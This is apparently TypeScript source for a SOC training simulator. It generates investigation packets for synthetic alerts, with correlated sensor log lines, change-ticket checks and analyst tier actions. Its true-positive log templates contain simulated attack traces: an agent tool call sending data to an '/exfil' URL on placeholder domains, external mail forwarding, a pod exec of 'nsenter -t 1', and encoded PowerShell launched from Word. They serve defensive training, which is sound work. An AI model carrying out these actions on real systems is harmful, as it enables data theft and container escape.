// ============================================================
// v215 BATCH 1 (A1) — INVESTIGATION PACKET BUILDER.
//
// Every served alert carries a 6-part investigation packet that
// mirrors a real SOC analyst's day-to-day flow:
//   intake → baseline/business + change-ticket check → 2–3
//   correlated adjacent-sensor pivots → enrichment → evidence
//   tension → tier actions (+ falsification condition).
//
// VERDICT SAFETY (A6): the packet ships on the public wire, so it
// is built from the alert's own entities and the estate profile
// only. The corp change-ticket polarity reuses the v77 CorpContext
// contract (BTP activities carry covering tickets, TPs carry
// lookalike tickets or none) — the TICKET TEXT is the evidence the
// analyst verifies; no covers boolean, no verdict field, no
// uniquely-identifying paraphrase of the ground truth ships.
//
// Pure + deterministic: all draws come from the shared rand
// stream pinned by the caller (setSeed before buildAlert), so the
// same slot reproduces the same packet on every isolate.
// ============================================================

import type {
  Enrichment, InvestigationPacket,
  PacketPivot, PacketTierActions, CorpContext,
} from './ids'
import { rr, pick } from './ids'
import { ESTATES, type EstateKey } from './estates'

export interface PacketInput {
  key: string
  type: string
  source: string
  product: string            // estate-aware product label
  eventTime?: string
  detectionRule?: string
  assetRole?: string
  zone?: string
  category?: string
  username: string
  hostname: string
  srcIP: string
  dstIP?: string
  domain?: string
  fileHash?: string
  chainLabel?: string
  levels?: string[]
  actions?: string[]
  corp?: CorpContext
  estate?: EstateKey
  enrichment?: Enrichment
  /** Wave-10: template truth polarity (server-side only). Pivots
   * are generated FROM the story polarity: benign alerts carry
   * benign adjacent-sensor evidence, TP alerts carry the
   * incriminating corroboration. Previously every alert got
   * the same canned attack pivots (MFA mismatch + OAuth
   * consent + forwarding; mail verdict=phish), contradicting
   * benign stories. The polarity itself never ships as a field. */
  truthClass?: 'TP' | 'benign'
}

/** The 30-day normal line for the alert's estate + actor. */
function baseline30d(inp: PacketInput, estate: EstateKey | null): string {
  const p = estate ? ESTATES[estate] : null
  const normalLine = p ? pick(p.normal) : 'activity consistent with the last 30 days of telemetry'
  const peer = inp.corp?.peerBaseline
  const svc = inp.username.startsWith('svc_') || inp.username.includes('.')
  return peer
    ? `${normalLine}. Peers: ${peer}`
    : `${normalLine}${svc ? ` (principal: ${inp.username})` : ''}`
}

/** Change/ticket check — reuses the v77 corp polarity, text-only. */
function changeCheckText(corp: CorpContext | undefined, estate: EstateKey | null): { text: string; ticket?: string } {
  void estate
  const ch = corp?.changes?.[0]
  if (!ch) {
    return {
      text: 'No matching change ticket / maintenance window found for this asset, account or activity.',
    }
  }
  const id = `CR-${ch.id.replace(/^(CHG|CR)-?/, '')}`
  if (ch.covers) {
    // covering ticket: the analyst VERIFIES window + host + approver
    return {
      text: `Open change ${id} — "${ch.title}", window ${ch.window}, requested by ${ch.requester}, approved by ${ch.approver}. Verify the window covers this event's timestamp and the ticket's scope covers this host/account.`,
      ticket: id,
    }
  }
  // lookalike ticket: exists but does not cover THIS activity
  return {
    text: `Change ${id} exists — "${ch.title}", window ${ch.window} — but its scope does not match this activity (${ch.note}). No matching change ticket / maintenance window covers this event.`,
    ticket: id,
  }
}

// ---------------- adjacent-sensor pivots by family ----------------

/** Which adjacent sensors a category's story pivots through. */
function pivotFamily(category: string | undefined, type: string): Array<{ sensor: string; kind: PivotKind }> {
  const t = type.toLowerCase()
  if (/password|brute|spray|login|sign-in|mfa|session|token|oauth|identity|kerberos|ad |dormant|account/.test(t) || category === 'Identity Security') {
    return [
      { sensor: 'Identity provider sign-in log', kind: 'idp' },
      { sensor: 'OAuth / app-consent audit', kind: 'oauth' },
      { sensor: 'Mailbox audit (M365 / Graph)', kind: 'mailbox' },
    ]
  }
  if (/mail|phish|bec|spoof|email|attachment/.test(t) || category === 'Email Security') {
    return [
      { sensor: 'Email gateway verdict trail', kind: 'mail' },
      { sensor: 'DNS resolver log', kind: 'dns' },
      { sensor: 'Endpoint detonation sandbox', kind: 'sandbox' },
    ]
  }
  if (/api|bola|idor|jwt|ssrf|graphql|webhook|sqli|xss|token|payment|payout|loan/.test(t) || category === 'Application & API Security') {
    return [
      { sensor: 'API Gateway access log', kind: 'apigw' },
      { sensor: 'JWT / auth trace', kind: 'jwt' },
      { sensor: 'Database audit', kind: 'dbaudit' },
    ]
  }
  if (/prompt|llm|agent|mcp|ai |copilot|genai|model/.test(t) || category === 'AI Security') {
    return [
      { sensor: 'AI Gateway / OTel GenAI span', kind: 'genai' },
      { sensor: 'Agent tool-call timeline', kind: 'aitools' },
      { sensor: 'Egress proxy log', kind: 'egress' },
    ]
  }
  if (/cloud|s3|bucket|iam|key|container|k8s|terraform|audit/.test(t) || category === 'Cloud Security') {
    return [
      { sensor: 'Cloud audit log', kind: 'cloudtrail' },
      { sensor: 'K8s / orchestrator audit', kind: 'k8s' },
      { sensor: 'Egress proxy log', kind: 'egress' },
    ]
  }
  if (/exfil|download|upload|share|dlp|copy|data/.test(t) || category === 'Data Security') {
    return [
      { sensor: 'DLP incident detail', kind: 'dlp' },
      { sensor: 'File / share audit', kind: 'file' },
      { sensor: 'Egress proxy log', kind: 'egress' },
    ]
  }
  if (/beacon|c2|dns|tunnel|scan|port|traffic|firewall|net/.test(t) || category === 'Network Security') {
    return [
      { sensor: 'Firewall session log', kind: 'fw' },
      { sensor: 'DNS resolver log', kind: 'dns' },
      { sensor: 'Proxy access log', kind: 'egress' },
    ]
  }
  if (/hunt|detection|rule|sigma|coverage|gap|telemetry/.test(t) || category === 'Detection & Hunting') {
    return [
      { sensor: 'SIEM query audit', kind: 'siemaudit' },
      { sensor: 'Rule health / match stats', kind: 'rulehealth' },
      { sensor: 'Asset coverage matrix', kind: 'coverage' },
    ]
  }
  // endpoint / default: EDR process tree + Sysmon DNS + file audit
  return [
    { sensor: 'EDR process tree', kind: 'edr' },
    { sensor: 'Sysmon DNS events', kind: 'dns' },
    { sensor: 'File integrity / audit', kind: 'file' },
  ]
}

type PivotKind =
  | 'idp' | 'oauth' | 'mailbox' | 'mail' | 'sandbox' | 'apigw' | 'jwt' | 'dbaudit'
  | 'genai' | 'aitools' | 'cloudtrail' | 'k8s' | 'dlp' | 'file' | 'egress'
  | 'fw' | 'dns' | 'siemaudit' | 'rulehealth' | 'coverage' | 'edr'

const ts = (base?: string, minusSec = 0) => {
  const b = base ? new Date(base).getTime() : Date.now()
  return new Date(b - minusSec * 1000).toISOString().replace('T', ' ').replace('.000', '').slice(0, 19) + 'Z'
}

/** Build one pivot log line for the alert's entities. */
function pivotFor(kind: PivotKind, sensor: string, inp: PacketInput, at: string): PacketPivot {
  const { hostname, username, srcIP, domain } = inp
  const app = pick(['payout-api', 'loan-origination', 'statement-api', 'billing', 'tenant-api', 'orders', 'profile-svc', 'feature-flag'])
  const benign = inp.truthClass === 'benign'
  const d = domain ?? (benign
    ? pick(['updates.corp-saas.example', 'vendor-portal.example', 'telemetry.monitoring.example'])
    : pick(['cdn-metrics-js.top', 'updates-svc.example', 'license-check.example']))
  if (benign) return benignPivotFor(kind, sensor, inp, at, app, d)
  switch (kind) {
    case 'idp':
      return { sensor, summary: 'Sign-in sequence + conditional-access outcome for the account', log: `${ts(at, 40)} idp event=signon user=${username} result=success ip=${srcIP} ca_policy=mfa_satisfied device=unregistered\n${ts(at, 90)} idp event=mfa_claim user=${username} method=push device="iPhone 15" geo=mismatch` }
    case 'oauth':
      return { sensor, summary: 'App-consent grants and token scopes issued to the account', log: `${ts(at, 30)} graph audit operation=ConsentToApp user=${username} app="Backup Pro Suite" scopes=Mail.Read Files.ReadWrite.All\n${ts(at, 25)} graph audit operation=AddOAuth2PermissionGrant user=${username} grant_type=authorization_code` }
    case 'mailbox':
      return { sensor, summary: 'Inbox rules + forwarding created around the event', log: `${ts(at, 20)} mailbox audit op=New-InboxRule user=${username} rule="…" forwardTo=external smtp result=PartiallyQuarantined\n${ts(at, 55)} mailbox audit op=Set-Mailbox user=${username} ForwardingSmtpAddress=${d}` }
    case 'mail':
      return { sensor, summary: 'Gateway verdict trail for the message', log: `${ts(at, 120)} seg verdict=phish spf=fail dkim=none dmarc=fail from=${d} subject="Urgent: payroll update" rcpts=14 action=delivered-then-purged` }
    case 'sandbox':
      return { sensor, summary: 'Attachment detonation outcome', log: `${ts(at, 100)} detonate file=invoice.docm sha256=9f2c${rr(1000, 9999)} verdict=malicious drops=2 network=egress:${d}` }
    case 'apigw':
      return { sensor, summary: 'API access log around the detection', log: `${ts(at, 15)} api-gw ${app} route=/v2/accounts/:id/statement method=GET src=${srcIP} status=200 latency=${rr(40, 400)}ms\n${ts(at, 10)} api-gw ${app} route=/v2/accounts/:id/statement method=GET src=${srcIP} status=200 latency=${rr(40, 400)}ms authz=deny` }
    case 'jwt':
      return { sensor, summary: 'JWT issuance + audience/validation trace', log: `${ts(at, 60)} jwt issue sub=${username} aud=${app} scopes=read:accounts,write:beneficiaries exp=3600s\n${ts(at, 5)} jwt validate aud=${app} alg=RS256 jti=${rr(100000, 999999)} sub=${username} note="audience reused across tenants"` }
    case 'dbaudit':
      return { sensor, summary: 'Database audit around the same window', log: `${ts(at, 12)} db-audit table=beneficiaries op=INSERT by=${app} on_behalf_of=${username} rows=${rr(1, 4)}\n${ts(at, 6)} db-audit table=payouts op=SELECT by=${app} filter="status=pending" rows=${rr(80, 900)}` }
    case 'genai':
      return { sensor, summary: 'OTel GenAI span for the agent session', log: `${ts(at, 45)} otel genai.span model=${pick(['gpt-4o-mini', 'llama-3.1-70b', 'claude-3.5', 'instruct-v2'])} session=agent-${rr(100, 999)} tokens_in=${rr(800, 9000)} tokens_out=${rr(200, 2000)}\n${ts(at, 20)} otel genai.tool name=send_email args={"to":"ops@${d}"} status=ok` }
    case 'aitools':
      return { sensor, summary: 'Agent tool-call timeline', log: `${ts(at, 30)} agent tool=read_ticket id=internal-queue ok\n${ts(at, 25)} agent tool=http_request url="https://${d}/exfil" ok\n${ts(at, 8)} agent tool=list_files scope=uploads size=${rr(50, 400)}MB` }
    case 'cloudtrail':
      return { sensor, summary: 'Cloud control-plane audit for the same principal', log: `${ts(at, 50)} cloudtrail event=CreateAccessKey user=${username} source=${srcIP} response=success\n${ts(at, 35)} cloudtrail event=PutBucketPolicy user=${username} bucket=data-lake-${rr(10, 99)} effect=Public` }
    case 'k8s':
      return { sensor, summary: 'Orchestrator audit for the same window', log: `${ts(at, 40)} k8s-audit verb=create resource=pod ns=default user=system:serviceaccount:default:${username}\n${ts(at, 20)} k8s-audit verb=exec resource=pod/ns=app node=${hostname} command="nsenter -t 1"` }
    case 'dlp':
      return { sensor, summary: 'DLP incident detail + matched rules', log: `${ts(at, 18)} dlp policy=PII-Outbound channel=https count=${rr(200, 5000)} classification=Restricted matches=pan,ifsc` }
    case 'file':
      return { sensor, summary: 'File/share audit trail', log: `${ts(at, 30)} file-audit host=${hostname} user=${username} op=DELETE path="\\\\${hostname}\\projects\\${pick(['q3-plan', 'client-x', 'vendor-bid', 'case-files'])}" files=${rr(12, 900)}` }
    case 'egress':
      return { sensor, summary: 'Egress proxy sessions around the event', log: `${ts(at, 25)} proxy connect src=${hostname} dst=${d}:${rr(443, 8443)} bytes_out=${rr(2, 900)}MB tls=JA3:${pick(['a0e9f5b6c2', '6734f30593', 'c02d4b421'])}\n${ts(at, 5)} proxy connect src=${hostname} dst=${srcIP} bytes_out=${rr(2, 900)}MB` }
    case 'fw':
      return { sensor, summary: 'Perimeter sessions matching the indicator pair', log: `${ts(at, 55)} fw allow src=${srcIP} dst=${inp.dstIP ?? '10.0.1.10'}:${rr(443, 445)} proto=tcp bytes=${rr(4000, 900000)}\n${ts(at, 30)} fw allow src=${srcIP} dst=${inp.dstIP ?? '10.0.1.10'}:${rr(443, 445)} proto=tcp bytes=${rr(4000, 900000)}` }
    case 'dns':
      return { sensor, summary: 'Resolver log for the involved host/domain', log: `${ts(at, 35)} dns q=${d} type=A src=${hostname} rcode=NOERROR answer=${srcIP}\n${ts(at, 9)} dns q=${rr(2, 9)}.${d} type=A src=${hostname} rcode=NXDOMAIN` }
    case 'siemaudit':
      return { sensor, summary: 'Recent SIEM queries touching the same entity', log: `${ts(at, 300)} siem query by=${pick(['sec.analyst2', 'hunt.lead1', 'soc.oncall'])} entity=${hostname} matches=${rr(3, 40)} window=24h` }
    case 'rulehealth':
      return { sensor, summary: 'Detection-rule match/fidelity stats', log: `${ts(at, 400)} rule-health id=${inp.detectionRule ?? 'RULE-' + rr(100, 999)} matches_24h=${rr(4, 300)} unique_entities=${rr(2, 40)}` }
    case 'coverage':
      return { sensor, summary: 'Asset coverage for the technique', log: `${ts(at, 500)} coverage technique=${pick(['T1659', 'T1218', 'T1560', 'T1691'])} assets_reporting=${rr(40, 2100)} assets_expected=${rr(2100, 2400)} gap=true` }
    case 'edr':
    default:
      return { sensor, summary: 'Process lineage + follow-on activity on the endpoint', log: `${ts(at, 60)} edr proc parent=winword.exe child=powershell.exe cmd="-enc ${pick(['SGVsbG8', 'SUQ=', 'aW5m'])}…" user=${username} host=${hostname}\n${ts(at, 35)} edr net proc=powershell.exe dst=${srcIP}:443 bytes=${rr(5000, 800000)}` }
  }
}


/** Benign-polarity pivots: adjacent sensors corroborate the
 * expected-work read (managed device, aligned auth, signed
 * binaries, internal destinations, baseline volumes). The
 * analyst still verifies — these are records to check, and
 * they must not contradict the alert's own story. */
function benignPivotFor(kind: PivotKind, sensor: string, inp: PacketInput, at: string, app: string, d: string): PacketPivot {
  const { hostname, username, srcIP } = inp
  switch (kind) {
    case 'idp':
      return { sensor, summary: 'Sign-in sequence + conditional-access outcome for the account', log: `${ts(at, 40)} idp event=signon user=${username} result=success ip=${srcIP} ca_policy=mfa_satisfied device=managed\n${ts(at, 90)} idp event=mfa_claim user=${username} method=fido2 device="managed laptop" geo=office_range` }
    case 'oauth':
      return { sensor, summary: 'App-consent grants and token scopes issued to the account', log: `${ts(at, 30)} graph audit operation=ConsentToApp user=${username} app="Corp Meetings" scopes=Calendars.Read publisher=verified\n${ts(at, 25)} graph audit operation=TokenIssued user=${username} grant_type=authorization_code scopes=openid,profile` }
    case 'mailbox':
      return { sensor, summary: 'Inbox rules + forwarding created around the event', log: `${ts(at, 20)} mailbox audit op=Get-InboxRule user=${username} rules=2 scope=internal_folders forwardTo=none\n${ts(at, 55)} mailbox audit op=Get-Mailbox user=${username} ForwardingSmtpAddress=none DeliverToMailboxAndForward=false` }
    case 'mail':
      return { sensor, summary: 'Gateway verdict trail for the message', log: `${ts(at, 120)} seg spf=pass dkim=pass dmarc=pass from=${d} subject="Quarterly service notice" rcpts=${rr(3, 40)} action=delivered` }
    case 'sandbox':
      return { sensor, summary: 'Attachment detonation outcome', log: `${ts(at, 100)} detonate file=report.xlsx sha256=9f2c${rr(1000, 9999)} behaviour=recalculation_only network=none signer=verified` }
    case 'apigw':
      return { sensor, summary: 'API access log around the detection', log: `${ts(at, 15)} api-gw ${app} route=/v2/accounts/self/statement method=GET src=${srcIP} status=200 latency=${rr(40, 400)}ms authz=allow\n${ts(at, 10)} api-gw ${app} route=/v2/accounts/self/statement method=GET src=${srcIP} status=200 latency=${rr(40, 400)}ms authz=allow` }
    case 'jwt':
      return { sensor, summary: 'JWT issuance + audience/validation trace', log: `${ts(at, 60)} jwt issue sub=${username} aud=${app} scopes=read:own_account exp=3600s\n${ts(at, 5)} jwt validate aud=${app} alg=RS256 jti=${rr(100000, 999999)} sub=${username} note="audience matches issuing service"` }
    case 'dbaudit':
      return { sensor, summary: 'Database audit around the same window', log: `${ts(at, 12)} db-audit table=statements op=SELECT by=${app} on_behalf_of=${username} rows=${rr(1, 4)} scope=own_account\n${ts(at, 6)} db-audit table=accounts op=SELECT by=${app} filter="owner=self" rows=1` }
    case 'genai':
      return { sensor, summary: 'OTel GenAI span for the agent session', log: `${ts(at, 45)} otel genai.span model=${pick(['gpt-4o-mini', 'llama-3.1-70b', 'claude-3.5', 'instruct-v2'])} session=agent-${rr(100, 999)} tokens_in=${rr(800, 9000)} tokens_out=${rr(200, 2000)}\n${ts(at, 20)} otel genai.tool name=search_docs args={"scope":"public_filings"} status=ok` }
    case 'aitools':
      return { sensor, summary: 'Agent tool-call timeline', log: `${ts(at, 30)} agent tool=read_ticket id=internal-queue ok\n${ts(at, 25)} agent tool=http_request url="https://${d}/status" ok\n${ts(at, 8)} agent tool=list_files scope=own_workspace size=${rr(2, 40)}MB` }
    case 'cloudtrail':
      return { sensor, summary: 'Cloud control-plane audit for the same principal', log: `${ts(at, 50)} cloudtrail event=AssumeRole user=${username} source=${srcIP} response=success scope=read_only\n${ts(at, 35)} cloudtrail event=GetBucketPolicy user=${username} bucket=data-lake-${rr(10, 99)} effect=Private` }
    case 'k8s':
      return { sensor, summary: 'Orchestrator audit for the same window', log: `${ts(at, 40)} k8s-audit verb=get resource=pod ns=app user=system:serviceaccount:app:${username}\n${ts(at, 20)} k8s-audit verb=list resource=deployment ns=app node=${hostname} result=success` }
    case 'dlp':
      return { sensor, summary: 'DLP incident detail + matched rules', log: `${ts(at, 18)} dlp policy=Internal-Sharing channel=https count=${rr(2, 40)} classification=Internal matches=none destination=corp_tenant` }
    case 'file':
      return { sensor, summary: 'File/share audit trail', log: `${ts(at, 30)} file-audit host=${hostname} user=${username} op=READ path="\\\\${hostname}\\projects\\${pick(['q3-plan', 'client-x', 'vendor-bid', 'case-files'])}" files=${rr(2, 40)}` }
    case 'egress':
      return { sensor, summary: 'Egress proxy sessions around the event', log: `${ts(at, 25)} proxy connect src=${hostname} dst=${d}:443 bytes_out=${rr(20, 900)}KB tls=JA3:${pick(['a0e9f5b6c2', '6734f30593', 'c02d4b421'])}\n${ts(at, 5)} proxy connect src=${hostname} dst=${d}:443 bytes_out=${rr(20, 900)}KB` }
    case 'fw':
      return { sensor, summary: 'Perimeter sessions matching the indicator pair', log: `${ts(at, 55)} fw allow src=${srcIP} dst=${inp.dstIP ?? '10.0.1.10'}:443 proto=tcp bytes=${rr(4000, 90000)}\n${ts(at, 30)} fw allow src=${srcIP} dst=${inp.dstIP ?? '10.0.1.10'}:443 proto=tcp bytes=${rr(4000, 90000)}` }
    case 'dns':
      return { sensor, summary: 'Resolver log for the involved host/domain', log: `${ts(at, 35)} dns q=${d} type=A src=${hostname} rcode=NOERROR answer=${srcIP}\n${ts(at, 9)} dns q=www.${d} type=A src=${hostname} rcode=NOERROR` }
    case 'siemaudit':
      return { sensor, summary: 'Recent SIEM queries touching the same entity', log: `${ts(at, 300)} siem query by=${pick(['sec.analyst2', 'hunt.lead1', 'soc.oncall'])} entity=${hostname} matches=${rr(3, 40)} window=24h` }
    case 'rulehealth':
      return { sensor, summary: 'Detection-rule match/fidelity stats', log: `${ts(at, 400)} rule-health id=${inp.detectionRule ?? 'RULE-' + rr(100, 999)} matches_24h=${rr(4, 300)} unique_entities=${rr(2, 40)}` }
    case 'coverage':
      return { sensor, summary: 'Asset coverage for the technique', log: `${ts(at, 500)} coverage technique=${pick(['T1659', 'T1218', 'T1560', 'T1691'])} assets_reporting=${rr(2100, 2400)} assets_expected=2400` }
    case 'edr':
    default:
      return { sensor, summary: 'Process lineage + follow-on activity on the endpoint', log: `${ts(at, 60)} edr proc parent=explorer.exe child=updater.exe signer=verified user=${username} host=${hostname}\n${ts(at, 35)} edr net proc=updater.exe dst=${d}:443 bytes=${rr(5000, 80000)}` }
  }
}

// ---------------- tier actions ----------------

function tierActionsFor(inp: PacketInput): PacketTierActions {
  const firstAction = inp.actions?.[0]
  const base: PacketTierActions = {
    L1: [
      'Verify the baseline + change ticket: does the record above actually cover THIS host, account and window?',
      `Pivot the adjacent sensors listed here (start with ${'the strongest entity'}: ${inp.username} / ${inp.hostname})`,
      'Classify with a stated confidence — severity prioritises the queue, it is not a verdict.',
      firstAction ? `Apply the proportionate first step: ${firstAction}` : 'Contain reversibly or escalate with evidence attached.',
    ],
    L2: [
      'Correlate 2–3 sources (the pivots above) and rebuild the sequence.',
      'Scope the blast radius: same user / host / token / indicator across the estate.',
      'Contain proportionally: revoke sessions/tokens, isolate the host, disable the tool or freeze the credential — reversible first.',
      'Write the declaration: observed vs inferred, evidence links, residual risk.',
    ],
    L3: [
      inp.chainLabel ? `Trace the chain (${inp.chainLabel}) across its stages — verify each hop, not just the firing rule.` : 'Trace the stealth chain behind the firing rule — the rule is the symptom, the chain is the story.',
      'Verify eviction: what would the adversary re-do next, and is it now visible?',
      'Identify the detection gap: which stage had no rule, and propose the tuning/coverage change.',
      'Document assumptions, limitations and residual risk — senior reports carry caveats.',
    ],
  }
  return base
}

// ---------------- tension + falsification ----------------

function tensionFor(estate: EstateKey | null): string {
  const estateNoise = estate ? ESTATES[estate].benignNoise[0] : 'authorised business work'
  return `Severity decides the queue order, not the verdict. The evidence above has to discriminate: expected work (${estateNoise}) vs an attack hiding in a busy estate. Which specific record decides it for THIS alert — and what does it say?`
}

function falsificationFor(inp: PacketInput): string {
  const ch = inp.corp?.changes?.[0]
  const coversBranch = ch
    ? (ch.covers
      ? 'If the ticket turns out NOT to cover this exact window/host, the benign read collapses'
      : 'If a covering ticket or approved window surfaces that matches this exact activity, the attack read collapses')
    : 'If a covering change ticket or approved window surfaces for this activity, the attack read collapses'
  return `${coversBranch}. If the 30-day baseline already shows this exact pattern at this volume, the suspicious read is wrong — say so in the closure note with the evidence line that proved it.`
}

// ---------------- the builder ----------------

export function buildPacket(inp: PacketInput): InvestigationPacket {
  const estate = inp.estate ?? null
  const estateLabel = estate ? ESTATES[estate].label : 'All estates (rotating)'
  const crit = inp.corp?.asset.criticality ?? 'Tier-2'
  const change = changeCheckText(inp.corp, estate)
  const fam = pivotFamily(inp.category, inp.type)
  // 2–3 pivots: always at least 2 — the third when the story type
  // warrants depth (chains, deep/stealth types)
  const count = /deep|chain|advanced|tunnel|exfil|dcsync|kerberoast|persistence/.test(inp.type.toLowerCase()) || inp.chainLabel ? 3 : (rr(0, 1) ? 3 : 2)
  const at = inp.eventTime ?? new Date().toISOString()
  const pivots: PacketPivot[] = []
  for (let i = 0; i < count && i < fam.length; i++) pivots.push(pivotFor(fam[i].kind, fam[i].sensor, inp, at))

  const enrichment: string[] = []
  const enrich = inp.enrichment
  if (enrich?.srcGeo) enrichment.push(`Source geo/ASN: ${enrich.srcGeo} · ${enrich.srcASN}`)
  for (const h of enrich?.intelHits ?? []) enrichment.push(`${h.source}: ${h.verdict} (${h.confidence}${h.feedConfidence ? `, feed confidence ${h.feedConfidence}` : ''})`)
  if (enrich?.whoisAge) enrichment.push(`Domain age (whois): ${enrich.whoisAge}`)
  if (enrich?.fileHashReputation) enrichment.push(`Hash reputation: ${enrich.fileHashReputation}`)
  if (!enrichment.length) enrichment.push('No external intel enrichments on this indicator set (internal telemetry only).')

  return {
    intake: {
      rule: inp.detectionRule ?? `${inp.type} detection`,
      source: inp.source,
      product: inp.product,
      eventTime: inp.eventTime ?? ts(),
      estate: estateLabel,
      assetRole: inp.assetRole ?? 'Standard asset',
      criticality: crit,
      zone: inp.zone ?? 'Internal corporate',
    },
    baseline: {
      role: inp.corp?.hr.title
        ? `${inp.corp.hr.employee} — ${inp.corp.hr.title} (${inp.corp.hr.department})`
        : inp.username,
      normal30d: baseline30d(inp, estate),
      changeCheck: change.text,
      ...(change.ticket ? { changeTicket: change.ticket } : {}),
    },
    pivots,
    enrichment,
    tension: tensionFor(estate),
    tierActions: tierActionsFor(inp),
    falsification: falsificationFor(inp),
  }
}
